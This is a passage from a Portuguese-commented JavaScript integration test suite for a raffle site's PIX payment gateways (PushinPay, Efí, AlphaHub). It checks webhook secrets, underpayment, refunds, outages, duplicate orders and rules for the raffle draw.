    await test('PushinPay: segredo ERRADO no cabeçalho ou na URL → 401; o alarme diz o formato recebido sem mostrar o valor', async () => {
        const ip = newIp();
        ok((await ppPost({ id: 'x', status: 'paid', value: 1 }, { ip, headers: { Authorization: 'Bearer chute-errado' } })).status === 401, 'cabeçalho');
        const a = await alertOf('webhook_forjado', { ip });
        ok(/Authorization com 19 caractere\(s\), começa com "Bearer", NÃO contém o segredo certo/.test(a.detail) && !/chute-errado/.test(a.detail), a.detail);
        ok((await ppPost({ id: 'x', status: 'paid', value: 1 }, { query: '?token=chute-errado' })).status === 401, 'URL');
    });
    await test('PushinPay: segredo certo em outros formatos ("Bearer Bearer", aspas, "Token") é aceito; segredo pela metade não', async () => {
        for (const value of [`Bearer Bearer ${ppToken}`, `"Bearer ${ppToken}"`, `Token ${ppToken}`, `  ${ppToken}  `]) {
            const r = await ppPost({}, { headers: { Authorization: value } });
            ok(r.status === 200, `${JSON.stringify(value.slice(0, 20))}: ${r.status}`);
        }
        ok((await ppPost({}, { headers: { Authorization: `Bearer ${ppToken.slice(0, 20)}` } })).status === 401, 'aceitou segredo pela metade');
        ok((await ppPost({}, { headers: { Authorization: `Bearer ${ppToken}x` } })).status === 401, 'aceitou segredo com sobra');
    });
    await test('PushinPay: teste do painel deles (com o segredo, sem transação) → 200, para conseguir salvar o webhook', async () => {
        const empty = await ppPost({}, { headers: { Authorization: ppToken } });
        ok(empty.status === 200, `vazio: ${empty.status} ${JSON.stringify(empty.data)}`);
        const other = await ppPost({ id: 'de-outro-sistema', status: 'paid', value: '100' }, { headers: { Authorization: `Bearer ${ppToken}` }, form: true });
        ok(other.status === 200 && /não encontrada/.test(other.data.message), `outra transação: ${other.status} ${JSON.stringify(other.data)}`);
    });
    await test('Sem PAYMENT_GATEWAY o pedido continua na AlphaHub (produção não muda sozinha)', async () => {
        const o = await call('POST', '/api/payment/create-order', { token: ppB, body: { raffleId: ppRaffleId, quantity: 10 } });
        ok(o.status === 200 && !o.data.processorNotice, `${o.status} ${JSON.stringify(o.data)}`);
        alphaOrder = o.data;
        const doc = await Order.findById(o.data.orderId);
        ok(doc.gateway === 'alphahub' && /^tx_test_/.test(doc.transactionId), `gateway ${doc.gateway} tx ${doc.transactionId}`);
    });
    await test('PAYMENT_GATEWAY=pushinpay: PIX na PushinPay, valor em CENTAVOS, webhook com o segredo e aviso obrigatório', async () => {
        process.env.PAYMENT_GATEWAY = 'pushinpay';
        const oldPublic = process.env.PUBLIC_URL;
        process.env.PUBLIC_URL = 'https://cotaaki.exemplo.com';
        try {
            const o = await call('POST', '/api/payment/create-order', { token: ppA, body: { raffleId: ppRaffleId, quantity: 10 } });
            ok(o.status === 200, `${o.status} ${JSON.stringify(o.data)}`);
            ppOrder = o.data;
            const sent = pp.cashIns[pp.cashIns.length - 1];
            ok(sent.value === 1000, `valor enviado: ${sent.value}`);
            ok(sent.webhook_url === `https://cotaaki.exemplo.com${PP_HOOK}?token=${encodeURIComponent(ppToken)}`, `webhook_url: ${sent.webhook_url}`);
            ok(pp.lastAuth === 'Bearer 75717|token-de-teste', `auth: ${pp.lastAuth}`);
            ok(/PUSHIN PAY atua exclusivamente como processadora/.test(o.data.processorNotice || ''), 'sem o aviso obrigatório');
            ok(o.data.pixCopyPaste.startsWith('EMV-PP-') && o.data.pixQRCode.startsWith('data:image/png;base64,'), JSON.stringify(o.data));
            const doc = await Order.findById(o.data.orderId);
            ok(doc.gateway === 'pushinpay', `gateway ${doc.gateway}`);
            const pend = await call('GET', `/api/payment/orders?raffleId=${ppRaffleId}`, { token: ppA });
            ok(/PUSHIN PAY/.test(pend.data.data[0].processorNotice || ''), '"Meus números" sem o aviso');
        } finally {
            if (oldPublic === undefined) delete process.env.PUBLIC_URL; else process.env.PUBLIC_URL = oldPublic;
        }
    });
    await test('PushinPay: consulta ao banco SÓ no "Já paguei" e no máximo 1 por minuto (regra deles: senão bloqueia a conta)', async () => {
        const before = pp.getHits;
        for (let i = 0; i < 3; i += 1) await call('GET', `/api/payment/orders/${ppOrder.orderId}`, { token: ppA });
        ok(pp.getHits === before, `consultou sozinho ${pp.getHits - before}x`);
        const first = await call('GET', `/api/payment/orders/${ppOrder.orderId}?check=1`, { token: ppA });
        ok(first.data.data.gatewayCheck === 'done' && pp.getHits === before + 1, `1ª: ${JSON.stringify(first.data.data)} hits ${pp.getHits - before}`);
        const second = await call('GET', `/api/payment/orders/${ppOrder.orderId}?check=1`, { token: ppA });
        ok(second.data.data.gatewayCheck === 'wait' && second.data.data.retryInSec > 0 && pp.getHits === before + 1, `2ª: ${JSON.stringify(second.data.data)}`);
    });
    await test('PushinPay: valor pago MENOR (em centavos) → 409, alarme e nada entregue', async () => {
        const r = await ppPost({ id: ppOrder.transactionId, status: 'paid', value: 500 }, { query: `?token=${encodeURIComponent(ppToken)}` });
        ok(r.status === 409, `status ${r.status}`);
        await alertOf('pagamento_valor_menor');
        ok((await Order.findById(ppOrder.orderId)).status === 'pending', 'pedido mudou');
    });
    await test('PushinPay: PIX pago (aviso em formulário, segredo na URL) → 10 números confirmados; repetido não entrega 2x', async () => {
        const body = { id: ppOrder.transactionId, status: 'paid', value: '1000', end_to_end_id: 'E000' };
        const r = await ppPost(body, { query: `?token=${encodeURIComponent(ppToken)}`, form: true });
        ok(r.status === 200 && /10 cota/.test(r.data.message), `${r.status} ${JSON.stringify(r.data)}`);
        const again = await ppPost(body, { headers: { Authorization: ppToken } });
        ok(again.status === 200 && /anteriormente/.test(again.data.message), JSON.stringify(again.data));
        const sold = await Quota.countDocuments({ raffleId: ppRaffleId, status: 'sold', orderId: ppOrder.orderId });
        ok(sold === 10, `vendidas ${sold}`);
        const st = await call('GET', `/api/payment/orders/${ppOrder.orderId}`, { token: ppA });
        ok(st.data.data.status === 'paid' && !st.data.data.processorNotice, JSON.stringify(st.data.data));
    });
    await test('Pedido ANTIGO da AlphaHub continua sendo confirmado pela AlphaHub depois da troca', async () => {
        const viaPp = await ppPost({ id: alphaOrder.transactionId, status: 'paid', value: 1000 }, { headers: { Authorization: ppToken } });
        ok(viaPp.status === 200 && /outro gateway/.test(viaPp.data.message), `PushinPay mexeu no pedido da AlphaHub: ${JSON.stringify(viaPp.data)}`);
        ok((await Order.findById(alphaOrder.orderId)).status === 'pending', 'pedido AlphaHub mudou pelo aviso da PushinPay');
        const raw = JSON.stringify({ event: 'order.approved', order: { transaction_code: alphaOrder.transactionId, status: 'approved', amount: '10.00' } });
        const sig = crypto.createHmac('sha256', process.env.ALPHAHUB_WEBHOOK_SECRET).update(raw).digest('hex');
        const w = await call('POST', '/api/payment/webhook', { raw, headers: { 'X-Webhook-Signature': sig } });
        ok(w.status === 200 && (await Order.findById(alphaOrder.orderId)).status === 'paid', `AlphaHub: ${w.status} ${JSON.stringify(w.data)}`);
    });
    await test('PushinPay: estorno avisado → cotas do pedido voltam ao estoque', async () => {
        const r = await ppPost({ id: ppOrder.transactionId, status: 'refunded', value: 1000 }, { headers: { Authorization: ppToken } });
        ok(r.status === 200 && /Estorno/.test(r.data.message), `${r.status} ${JSON.stringify(r.data)}`);
        const doc = await Order.findById(ppOrder.orderId);
        const sold = await Quota.countDocuments({ raffleId: ppRaffleId, status: 'sold', orderId: ppOrder.orderId });
        ok(doc.status === 'refunded' && sold === 0, `status ${doc.status} vendidas ${sold}`);
    });
    await test('PushinPay recusando cobranças ("Vendas suspensas") → cliente vê "indisponível", cotas liberadas e alarme ao admin', async () => {
        pp.suspended = true;
        try {
            const o = await call('POST', '/api/payment/create-order', { token: ppC, body: { raffleId: ppRaffleId, quantity: 10 } });
            ok(o.status === 503 && /indispon/i.test(o.data.message) && !/suspensas/i.test(o.data.message), `${o.status} ${JSON.stringify(o.data)}`);
            const a = await alertOf('gateway_recusou_pix');
            ok(a.severity === 'alto' && /Vendas suspensas/.test(a.detail), JSON.stringify(a));
            const me = await User.findOne({ email: 'pp3@exemplo.com' });
            ok((await Quota.countDocuments({ raffleId: ppRaffleId, status: 'reserved', ownerId: me._id })) === 0, 'cotas ficaram presas');
        } finally {
            pp.suspended = false;
        }
    });
    await test('PushinPay: aviso desconhecido (ex.: MED em outro formato) → nada muda e alarme para o admin conferir', async () => {
        const o = await call('POST', '/api/payment/create-order', { token: ppC, body: { raffleId: ppRaffleId, quantity: 10 } });
        ok(o.status === 200, `${o.status} ${JSON.stringify(o.data)}`);
        const r = await ppPost({ id: o.data.transactionId, status: 'infracao_aberta_xyz' }, { headers: { Authorization: ppToken } });
        ok(r.status === 200, `status ${r.status}`);
        const a = await alertOf('pagamento_evento_desconhecido');
        ok(/infracao_aberta_xyz/.test(a.detail), JSON.stringify(a));
        ok((await Order.findById(o.data.orderId)).status === 'pending', 'pedido mudou');
        const exp = await ppPost({ id: o.data.transactionId, status: 'expired' }, { headers: { Authorization: ppToken } });
        ok(exp.status === 200 && (await Order.findById(o.data.orderId)).status === 'cancelled', `expirado: ${JSON.stringify(exp.data)}`);
    });
    // Volta ao gateway padrão para as próximas seções
    process.env.PAYMENT_GATEWAY = '';
    await Quota.deleteMany({ raffleId: ppRaffleId });
    await Raffle.deleteOne({ _id: ppRaffleId });

    console.log('\n== 8c. Pagamento Efí (gateway novo) ==');
    await clearLimits();
    panelToken = await panelLogin(adminPw);
    const efiToken = process.env.EFI_WEBHOOK_TOKEN;
    const efiHook = (query, body, ip) => call('POST', `/api/payment/webhook/efi/pix${query}`, { body, ip });
    const efFd = new FormData();
    efFd.append('title', 'Rifa Efí'); efFd.append('pricePerQuota', '1'); efFd.append('totalQuotas', '100');
    efFd.append('federalContest', '6125'); efFd.append('drawDate', new Date(Date.now() + 86400000).toISOString());
    const efRaffleId = (await (await fetch(`${BASE}/api/admin/create-raffle`, { method: 'POST', headers: { Authorization: `Bearer ${panelToken}`, 'X-Forwarded-For': newIp() }, body: efFd })).json()).data.id;
    await call('PATCH', `/api/raffles/${efRaffleId}/toggle`, { token: panelToken });
    const efA = await ppCustomer(11, 'Elisa Efi');
    const efB = await ppCustomer(12, 'Enzo Efi');
    const efC = await ppCustomer(13, 'Erica Efi');
    const { sweepEfiOrders } = need('controllers/paymentController');
    const { expireReservations } = need('services/reservationService');
    const pay = (txid, valor, extra = {}) => { const c = efi.cob.get(txid); c.status = 'CONCLUIDA'; c.pix = [{ endToEndId: `E${txid}`, txid, valor, horario: new Date().toISOString(), ...extra }]; };
    process.env.PAYMENT_GATEWAY = 'efi';
    let efOrder;
    let efFirst;

    await test('Efí: PIX com txid do pedido, valor em reais, prazo = reserva, certificado/token; sem aviso de terceiros', async () => {
        const o = await call('POST', '/api/payment/create-order', { token: efA, body: { raffleId: efRaffleId, quantity: 10 } });
        ok(o.status === 200, `${o.status} ${JSON.stringify(o.data)}`);
        efFirst = o.data;
        const put = efi.puts[efi.puts.length - 1];
        ok(put.txid === `cotaaki${o.data.orderId}` && /^[a-zA-Z0-9]{26,35}$/.test(put.txid), `txid ${put.txid}`);
        ok(put.body.valor.original === '10.00' && put.body.chave === process.env.EFI_PIX_KEY, JSON.stringify(put.body));
        ok(put.body.calendario.expiracao > 60 && put.body.calendario.expiracao <= 30 * 60, `expiração ${put.body.calendario.expiracao}`);
        ok(put.auth === 'Bearer tok-1' && efi.basic === `Basic ${Buffer.from('Client_Id_teste:Client_Secret_teste').toString('base64')}`, `auth ${put.auth} / ${efi.basic}`);
        ok(o.data.pixCopyPaste === `EMV-EFI-${put.txid}` && !o.data.processorNotice, JSON.stringify(o.data));
        ok((await Order.findById(o.data.orderId)).gateway === 'efi', 'gateway do pedido');
    });
    await test('Efí: cliente pede de novo → pedido anterior cancelado e o QR antigo REMOVIDO na Efí (ninguém paga PIX velho)', async () => {
        const o = await call('POST', '/api/payment/create-order', { token: efA, body: { raffleId: efRaffleId, quantity: 10 } });
        ok(o.status === 200, `${o.status} ${JSON.stringify(o.data)}`);
        efOrder = o.data;
        await sleep(300);
        ok((await Order.findById(efFirst.orderId)).status === 'cancelled', 'anterior não foi cancelado');
        ok(efi.patches.includes(efFirst.transactionId) && efi.cob.get(efFirst.transactionId).status === 'REMOVIDA_PELO_USUARIO_RECEBEDOR', `remoções: ${efi.patches.join(',')}`);
    });
    await test('Efí: aviso SEM o segredo → 401 e alarme CRÍTICO; com segredo mas a Efí diz "ATIVA" → nada entregue (aviso não é prova)', async () => {
        const ip = newIp();
        const forged = await efiHook('', { pix: [{ txid: efOrder.transactionId, valor: '10.00', endToEndId: 'Efalso' }] }, ip);
        ok(forged.status === 401, `sem segredo: ${forged.status}`);
        await alertOf('webhook_forjado', { ip });
        const lie = await efiHook(`?hmac=${efiToken}&ignorar=`, { pix: [{ txid: efOrder.transactionId, valor: '10.00', endToEndId: 'Efalso' }] });
        ok(lie.status === 200 && (await Order.findById(efOrder.orderId)).status === 'pending', `aviso mentiroso entregou: ${JSON.stringify(lie.data)}`);
        const test0 = await efiHook(`?hmac=${efiToken}`, {});
        ok(test0.status === 200, `teste do cadastro: ${test0.status}`);
    });
    await test('Efí: pagou (Efí "CONCLUIDA") → aviso confere na Efí e entrega 10 números; repetido não entrega 2x', async () => {
        pay(efOrder.transactionId, '10.00');
        const r = await efiHook(`?hmac=${efiToken}&ignorar=`, { pix: [{ txid: efOrder.transactionId, valor: '10.00' }] });
        ok(r.status === 200, `${r.status} ${JSON.stringify(r.data)}`);
        ok((await Order.findById(efOrder.orderId)).status === 'paid', 'não pagou');
        await efiHook(`?hmac=${efiToken}`, { pix: [{ txid: efOrder.transactionId, valor: '10.00' }] });
        const sold = await Quota.countDocuments({ raffleId: efRaffleId, status: 'sold', orderId: efOrder.orderId });
        ok(sold === 10, `vendidas ${sold}`);
        const st = await call('GET', `/api/payment/orders/${efOrder.orderId}`, { token: efA });
        ok(st.data.data.status === 'paid', st.data.data.status);
    });
    await test('Efí: SEM webhook, a conferência automática entrega — inclusive quem pagou no último segundo (pedido já expirado)', async () => {
        const o = await call('POST', '/api/payment/create-order', { token: efB, body: { raffleId: efRaffleId, quantity: 10 } });
        ok(o.status === 200, `${o.status} ${JSON.stringify(o.data)}`);
        pay(o.data.transactionId, '10.00');
        await Order.updateOne({ _id: o.data.orderId }, { $set: { expiresAt: new Date(Date.now() - 1000) } });
        await expireReservations();
        ok((await Order.findById(o.data.orderId)).status === 'expired', 'não expirou');
        await sleep(200);
        await sweepEfiOrders();
        const doc = await Order.findById(o.data.orderId);
        ok(doc.status === 'paid' && doc.shortfall === 0, `status ${doc.status} falta ${doc.shortfall}`);
    });
    await test('Efí: pago com valor MENOR → nada entregue e alarme', async () => {
        const o = await call('POST', '/api/payment/create-order', { token: efC, body: { raffleId: efRaffleId, quantity: 10 } });
        ok(o.status === 200, `${o.status} ${JSON.stringify(o.data)}`);
        pay(o.data.transactionId, '5.00');
        const r = await efiHook(`?hmac=${efiToken}`, { pix: [{ txid: o.data.transactionId }] });
        ok(r.status === 200 && (await Order.findById(o.data.orderId)).status === 'pending', 'entregou com valor menor');
        const a = await alertOf('pagamento_valor_menor', { detail: { $regex: o.data.orderId } });
        ok(/Efí/.test(a.detail), a.detail);
    });
    await test('Efí: Pix DEVOLVIDO (estorno/MED) → cotas retiradas e alarme', async () => {
        const c = efi.cob.get(efOrder.transactionId);
        c.pix[0].devolucoes = [{ id: 'D1', rtrId: 'Dxxx', valor: '10.00', status: 'DEVOLVIDO', natureza: 'MED_FRAUDE' }];
        const r = await efiHook(`?hmac=${efiToken}`, { pix: [{ txid: efOrder.transactionId, devolucoes: c.pix[0].devolucoes }] });
        ok(r.status === 200, `${r.status}`);
        const doc = await Order.findById(efOrder.orderId);
        const sold = await Quota.countDocuments({ raffleId: efRaffleId, status: 'sold', orderId: efOrder.orderId });
        ok(doc.status === 'refunded' && sold === 0, `status ${doc.status} vendidas ${sold}`);
        await alertOf('pagamento_devolvido');
    });
    await test('Efí recusando cobrança (ex.: chave inválida) → cliente vê "indisponível", cotas liberadas e alarme ao admin', async () => {
        efi.fail = true;
        try {
            const o = await call('POST', '/api/payment/create-order', { token: efC, body: { raffleId: efRaffleId, quantity: 10 } });
            ok(o.status === 503 && /indispon/i.test(o.data.message), `${o.status} ${JSON.stringify(o.data)}`);
            const a = await alertOf('gateway_recusou_pix', { detail: { $regex: 'efi' } });
            ok(/chave_invalida/.test(a.detail), a.detail);
            const me = await User.findOne({ email: 'pp13@exemplo.com' });
            ok((await Quota.countDocuments({ raffleId: efRaffleId, status: 'reserved', ownerId: me._id })) === 0, 'cotas presas');
        } finally {
            efi.fail = false;
        }
    });
    await test('Gateway FORA DO AR (como a AlphaHub em 16/12) → cliente vê erro e o admin recebe alarme na hora', async () => {
        const oldUrl = process.env.ALPHAHUB_API_URL;
        process.env.PAYMENT_GATEWAY = 'alphahub';
        process.env.ALPHAHUB_API_URL = 'http://127.0.0.1:9/api';
        try {
            await SecurityAlert.deleteMany({ type: 'gateway_recusou_pix' });
            const o = await call('POST', '/api/payment/create-order', { token: efC, body: { raffleId: efRaffleId, quantity: 10 } });
            ok(o.status >= 500, `${o.status} ${JSON.stringify(o.data)}`);
            const a = await alertOf('gateway_recusou_pix');
            ok(/alphahub/.test(a.detail) && a.severity === 'alto', a.detail);
        } finally {
            process.env.ALPHAHUB_API_URL = oldUrl;
        }
    });
    process.env.PAYMENT_GATEWAY = 'efi';
    const efOrderFor = async (token, quantity = 10) => {
        const o = await call('POST', '/api/payment/create-order', { token, body: { raffleId: efRaffleId, quantity } });
        ok(o.status === 200, `pedido: ${o.status} ${JSON.stringify(o.data)}`);
        return o.data;
    };
    const HOUR = 3600 * 1000;
    // Como se o pedido tivesse sido feito há 5 h (servidor fora do ar desde então)
    const ageOrder = (id) => Order.collection.updateOne({ _id: new mongoose.Types.ObjectId(id) }, { $set: { createdAt: new Date(Date.now() - 5 * HOUR), expiresAt: new Date(Date.now() - 4.5 * HOUR) } });
    const soldOf = (id) => Quota.countDocuments({ raffleId: efRaffleId, status: 'sold', orderId: id });
    const efD = await ppCustomer(14, 'Davi Queda');
    const efE = await ppCustomer(15, 'Eva Queda');
    const efF = await ppCustomer(16, 'Fabio Duplo');
    const efG = await ppCustomer(17, 'Gisele Parcial');
    let efWinner;
    await test('Servidor fora do ar por HORAS: quem pagou nesse tempo recebe quando ele volta; quem não pagou sai da conferência', async () => {
        const paid = await efOrderFor(efD);
        const unpaid = await efOrderFor(efE);
        pay(paid.transactionId, '10.00');
        await ageOrder(paid.orderId); await ageOrder(unpaid.orderId);
        await expireReservations();
        await sleep(200);
        await sweepEfiOrders();
        const doc = await Order.findById(paid.orderId);
        ok(doc.status === 'paid' && (await soldOf(paid.orderId)) === 10, `PIX pago durante a queda ficou "${doc.status}" e ninguém foi avisado`);
        const other = await Order.findById(unpaid.orderId);
        ok(other.status === 'expired' && other.gatewayFinalCheckAt, `não pago: ${other.status} / conferência final ${other.gatewayFinalCheckAt}`);
        await sleep(50);
        const finals = await Order.countDocuments({ gateway: 'efi', status: 'expired', gatewayFinalCheckAt: null, expiresAt: { $lt: new Date(Date.now() - HOUR) } });
        ok(finals === 0, `${finals} pedido(s) antigo(s) sem resposta final`);
    });
    await test('Ao voltar de uma queda, conferir ANTES de expirar entrega os mesmos números que o cliente viu', async () => {
        const o = await efOrderFor(efE);
        pay(o.transactionId, '10.00');
        await ageOrder(o.orderId);
        await sweepEfiOrders();
        await expireReservations();
        const doc = await Order.findById(o.orderId);
        const numbers = (await Quota.find({ orderId: o.orderId, status: 'sold' })).map((q) => q.number).sort();
        ok(doc.status === 'paid' && !doc.replacedNumbers.length && numbers.join() === o.reservedQuotaNumbers.join(), `${doc.status} ${numbers.join()} x ${o.reservedQuotaNumbers.join()}`);
        efWinner = { ...o, numbers };
    });
    await test('Dois pedidos quase juntos (duas abas): o PIX cancelado não vai para o cliente; se for pago mesmo assim, não some', async () => {
        efi.delayPut = 900;
        const first = call('POST', '/api/payment/create-order', { token: efF, body: { raffleId: efRaffleId, quantity: 10 } });
        await sleep(350);
        const second = await efOrderFor(efF);
        const a = await first;
        ok(a.status === 409 && !a.data.pixCopyPaste, `cliente recebeu um PIX de pedido cancelado: ${a.status} ${JSON.stringify(a.data).slice(0, 160)}`);
        const me = await User.findOne({ email: 'pp16@exemplo.com' });
        const orders = await Order.find({ userId: me._id }).sort({ createdAt: 1 });
        ok(orders.length === 2 && orders[0].status === 'cancelled' && orders[0].transactionId && String(orders[1]._id) === second.orderId, orders.map((x) => `${x.status}/${x.transactionId}`).join(' '));
        await sleep(200);
        ok(efi.patches.includes(orders[0].transactionId), 'o QR do pedido cancelado continuou valendo na Efí');
        pay(orders[0].transactionId, '10.00');
        await sweepEfiOrders();
        ok((await Order.findById(orders[0]._id)).status === 'paid' && (await soldOf(orders[0]._id)) === 10, 'pagamento do primeiro PIX se perdeu');
    });
    await test('Efí: devolver só as cotas que FALTARAM não retira as que o cliente pagou; a lista de reembolsos se resolve sozinha', async () => {
        const o = await efOrderFor(efG);
        pay(o.transactionId, '10.00');
        await efiHook(`?hmac=${efiToken}`, { pix: [{ txid: o.transactionId }] });
        // Como se 3 números já tivessem sido vendidos para outra pessoa
        const three = (await Quota.find({ orderId: o.orderId }).limit(3)).map((q) => q._id);
        await Quota.updateMany({ _id: { $in: three } }, { $set: { status: 'available' }, $unset: { ownerId: 1, orderId: 1 } });
        await Order.updateOne({ _id: o.orderId }, { $set: { shortfall: 3 } });
        const listed = async () => (await call('GET', '/api/admin/refunds', { token: panelToken })).data.data.some((r) => String(r.id) === o.orderId);
        ok(await listed(), 'devia estar na lista de reembolsos');
        const c = efi.cob.get(o.transactionId);
        c.pix[0].devolucoes = [{ id: 'D2', valor: '3.00', status: 'DEVOLVIDO' }];
        await efiHook(`?hmac=${efiToken}`, { pix: [{ txid: o.transactionId }] });
        const doc = await Order.findById(o.orderId);
        ok(doc.status === 'paid' && (await soldOf(o.orderId)) === 7, `reembolso de 3 cotas deixou o pedido "${doc.status}" com ${await soldOf(o.orderId)} cota(s)`);
        ok(!(await listed()), 'continuou na lista de reembolsos depois de devolvido');
        // Já a devolução do valor inteiro (MED) retira tudo
        c.pix[0].devolucoes.push({ id: 'D3', valor: '7.00', status: 'DEVOLVIDO' });
        await sweepEfiOrders({ refundSweep: true });
        ok((await Order.findById(o.orderId)).status === 'refunded' && (await soldOf(o.orderId)) === 0, 'devolução total não retirou as cotas');
    });
    await test('Efí: a vigia de estornos passa por TODOS os pagos, em lotes (não só os mais recentes)', async () => {
        const paid = await Order.find({ gateway: 'efi', status: 'paid' }).sort({ _id: 1 });
        ok(paid.length >= 3, `poucos pagos para o teste: ${paid.length}`);
        const oldest = paid[0];
        efi.cob.get(oldest.transactionId).pix[0].devolucoes = [{ id: 'D4', valor: '10.00', status: 'DEVOLVIDO' }];
        for (let i = 0; i < paid.length + 1; i += 1) await sweepEfiOrders({ refundSweep: true, refundBatch: 1 });
        ok((await Order.findById(oldest._id)).status === 'refunded', 'estorno do pedido mais antigo não foi visto');
    });
    await test('Efí sem responder à conferência → alarme ao admin; quando volta, o PIX pago é entregue', async () => {
        const o = await efOrderFor(efG);
        pay(o.transactionId, '10.00');
        efi.down = true;
        try {
            for (let i = 0; i < 3; i += 1) await efiHook(`?hmac=${efiToken}`, { pix: [{ txid: o.transactionId }] });
            const a = await alertOf('gateway_sem_resposta');
            ok(a.severity === 'alto' && (await Order.findById(o.orderId)).status === 'pending', `${a.severity}`);
        } finally {
            efi.down = false;
        }
        await efiHook(`?hmac=${efiToken}`, { pix: [{ txid: o.transactionId }] });
        ok((await Order.findById(o.orderId)).status === 'paid', 'não entregou quando a Efí voltou');
    });
    await test('Sorteio: número cujo Pix foi DEVOLVIDO não pode ser lançado como ganhador (confere na Efí na hora)', async () => {
        await call('PATCH', `/api/raffles/${efRaffleId}/toggle`, { token: panelToken });
        efi.cob.get(efWinner.transactionId).pix[0].devolucoes = [{ id: 'D5', valor: '10.00', status: 'DEVOLVIDO' }];
        const draw = await call('POST', `/api/admin/raffle/${efRaffleId}/draw`, { token: panelToken, body: { winningNumber: efWinner.numbers[0], drawReference: 'Loteria Federal, concurso 6125' } });
        ok(draw.status === 409 && /DEVOLVIDO/.test(draw.data.message), `${draw.status} ${JSON.stringify(draw.data)}`);
        ok((await Raffle.findById(efRaffleId)).status !== 'completed', 'rifa foi encerrada com ganhador que pegou o dinheiro de volta');
    });
    process.env.PAYMENT_GATEWAY = '';
    await Quota.deleteMany({ raffleId: efRaffleId });
    await Raffle.deleteOne({ _id: efRaffleId });

    console.log('\n== 9. Sorteio (horário só informativo; "pagar só se ganhar" bloqueado) ==');
    await clearLimits();
    panelToken = await panelLogin(adminPw);
    const signWebhook = (payload) => {
        const raw = JSON.stringify(payload);
        return { raw, sig: crypto.createHmac('sha256', process.env.ALPHAHUB_WEBHOOK_SECRET).update(raw).digest('hex') };
    };
    async function createRaffleApi(drawInMs, totalQuotas = 100) {
        const fd = new FormData();
        fd.append('title', 'Rifa do Teste');
        fd.append('pricePerQuota', '1');
        fd.append('totalQuotas', String(totalQuotas));
        fd.append('federalContest', '6123');
        fd.append('drawDate', new Date(Date.now() + drawInMs).toISOString());
        const res = await fetch(`${BASE}/api/admin/create-raffle`, { method: 'POST', headers: { Authorization: `Bearer ${panelToken}`, 'X-Forwarded-For': newIp() }, body: fd });
        return { status: res.status, data: await res.json() };
    }
    let raffleId;
    await test('Rifa é criada e ativada; a data do sorteio só aparece (nada automático)', async () => {
        const r = await createRaffleApi(20 * 60000);
        ok(r.status === 201, `${r.status} ${JSON.stringify(r.data)}`);
        raffleId = r.data.data.id;
        const t = await call('PATCH', `/api/raffles/${raffleId}/toggle`, { token: panelToken });
        ok(t.status === 200, `ativar: ${t.status} ${JSON.stringify(t.data)}`);
        const pub = await call('GET', `/api/raffles/${raffleId}`);
        ok(pub.data.data.drawDate && pub.data.data.salesCloseAt === undefined, JSON.stringify(pub.data.data));
    });
    await test('Rifa grande: cotas gravadas em lotes, todas certas (100 mil de uma vez derrubavam o servidor)', async () => {
        const r = await createRaffleApi(20 * 60000, 12001); // 3 lotes, o último com 1 cota
        ok(r.status === 201, `${r.status} ${JSON.stringify(r.data)}`);
        const id = new mongoose.Types.ObjectId(r.data.data.id);
        const total = await Quota.countDocuments({ raffleId: id, status: 'available' });
        ok(total === 12001, `gerou ${total} cotas`);
        const [first, last] = await Promise.all(['00001', '12001'].map((number) => Quota.findOne({ raffleId: id, number })));
        ok(first && last && last.createdAt && last.status === 'available', 'primeira/última cota faltando ou incompleta');
        await Quota.deleteMany({ raffleId: id });
        await Raffle.deleteOne({ _id: id });
    });
    await test('Editar rifa: corrige nome; preço trava com compras; concurso com vendas gera alarme e trava após encerrar', async () => {
        const r = await createRaffleApi(20 * 60000);
        const id = r.data.data.id;
        const url = `/api/admin/raffle/${id}`;
        const edit = (body, token = panelToken) => call('PATCH', url, { token, body });

        ok((await edit({ title: 'Invasor' }, customerToken)).status === 403, 'cliente editou a rifa');
        const fixed = await edit({ title: 'Rifa Corrigida', description: 'Nova descrição', pricePerQuota: '2.5', quickSelectPackages: '[10,20]' });
        ok(fixed.status === 200 && fixed.data.data.title === 'Rifa Corrigida' && fixed.data.data.pricePerQuota === 2.5, `${fixed.status} ${JSON.stringify(fixed.data)}`);
        ok((await edit({ title: '   ' })).status === 400, 'aceitou título vazio');

        // Com uma cota vendida: preço bloqueado (+ alarme); concurso muda, mas com alarme
        await Quota.updateOne({ raffleId: id, number: '001' }, { $set: { status: 'sold', ownerId: new mongoose.Types.ObjectId() } });
        const price = await edit({ pricePerQuota: '0.5' });
        ok(price.status === 409, `preço mudou com venda: ${price.status}`);
        ok((await Raffle.findById(id)).pricePerQuota === 2.5, 'preço gravado mesmo bloqueado');
        await alertOf('rifa_preco_bloqueado');
        const contest = await edit({ federalContest: '6200' });
        ok(contest.status === 200 && contest.data.data.federalContest === '6200', `${contest.status} ${JSON.stringify(contest.data)}`);
        const a = await alertOf('rifa_sorteio_alterado');
        ok(a.severity === 'alto' && /6123 → 6200/.test(a.detail), JSON.stringify(a));

        // Vendas encerradas com cota vendida: concurso/data travam; rifa sorteada não edita
        await Raffle.updateOne({ _id: id }, { $set: { salesClosedAt: new Date(), isActive: false, status: 'inactive' } });
        ok((await edit({ federalContest: '6300' })).status === 409, 'mudou o concurso depois de encerrar as vendas');
        ok((await Raffle.findById(id)).federalContest === '6200', 'concurso gravado mesmo bloqueado');
        await Raffle.updateOne({ _id: id }, { $set: { status: 'completed' } });
        ok((await edit({ title: 'Depois do sorteio' })).status === 409, 'editou rifa sorteada');

        await Quota.deleteMany({ raffleId: id });
        await Raffle.deleteOne({ _id: id });
    });
    await test('Ranking dos maiores compradores: ordem, empate, ultrapassagem, estorno e nenhum dado pessoal no site', async () => {
        const { clearTopBuyersCache } = need('services/topBuyers');
        const r = await createRaffleApi(20 * 60000, 200);
        const id = r.data.data.id;
        const raffleOid = new mongoose.Types.ObjectId(id);
        const url = `/api/admin/raffle/${id}`;
        const edit = (topBuyerPrizes) => call('PATCH', url, { token: panelToken, body: { topBuyerPrizes } });
        const ranking = async () => { clearTopBuyersCache(); return call('GET', `/api/raffles/${id}/top-buyers`); };

        // Rifa sem prêmios continua como antes: sem ranking. Rascunho não aparece para o público
        ok(r.data.data.topBuyerPrizes.length === 0, 'rifa nova nasceu com ranking');
        ok((await ranking()).status === 404, 'ranking de rascunho ficou público');
        for (const bad of [[500, 0, 100], [1, 2, 3, 4], [-5], ['abc'], [2000000], [{ a: 1 }], [true], '500,00']) {
            const res = await edit(bad);
            ok(res.status === 400, `aceitou prêmios ${JSON.stringify(bad)}: ${res.status}`);
        }
        const saved = await edit('[500,200.5,100]'); // o painel manda como texto JSON
